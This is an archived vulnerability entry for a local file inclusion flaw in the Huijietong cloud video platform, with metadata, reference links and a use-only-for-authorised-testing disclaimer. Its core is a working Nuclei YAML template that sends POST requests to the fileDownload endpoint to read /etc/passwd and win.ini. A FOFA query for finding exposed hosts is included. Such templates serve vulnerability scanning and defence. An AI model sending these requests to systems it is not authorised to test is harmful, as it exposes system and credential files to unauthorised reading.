---
title: 'huijietong-cloud-fileread: Huijietong - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Huijietong
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huijietong-cloud-fileread.yaml
biupoc_url: https://poc.biu.life/ti/P1MKmLaNgmljctl7kN3MaNt9dntZbaSoG3_RmqB3gzlEv_oXAnpHyBW-bOD4CIhWOlXd2akBc9qsBctnmwXq_jrp3EnhK545aaN8
references:
- https://www.vulncheck.com/advisories/huijietong-cloud-video-platform-filedownload-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huijietong-cloud-fileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.greynoise.io/resources/noiseletter-march-2026
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
---

# huijietong-cloud-fileread: Huijietong - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P1MKmLaNgmljctl7kN3MaNt9dntZbaSoG3_RmqB3gzlEv_oXAnpHyBW-bOD4CIhWOlXd2akBc9qsBctnmwXq_jrp3EnhK545aaN8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huijietong
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Huijietong is vulnerable to local file inclusion.

## PoC

```yaml
id: huijietong-cloud-fileread

info:
  name: Huijietong - Local File Inclusion
  author: princechaddha,ritikchaddha
  severity: high
  description: Huijietong is vulnerable to local file inclusion.
  metadata:
    max-request: 2
    fofa-query: body="/him/api/rest/v1.0/node/role"
  tags: huijietong,lfi,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/fileDownload?action=downloadBackupFile"

    body: 'fullPath=/etc/passwd'

  - method: POST
    path:
      - "{{BaseURL}}/fileDownload?action=downloadBackupFile"

    body: 'fullPath=/Windows/win.ini'

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"
          - "\\[(font|extension|file)s\\]"
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f2fe46c8013d2cc20b1705fca4a84ae33daa07cc7cef8125fea5b9e69b674ec402207515247e21fae2af12d69745ae8ae356a5d36f313027525d149d04b43881a921:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huijietong-cloud-fileread-huijietong-local-file-inclusion.yaml`](../../pocs/2025/2025_huijietong-cloud-fileread-huijietong-local-file-inclusion.yaml)


## 参考链接

- https://www.vulncheck.com/advisories/huijietong-cloud-video-platform-filedownload-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huijietong-cloud-fileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.greynoise.io/resources/noiseletter-march-2026
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
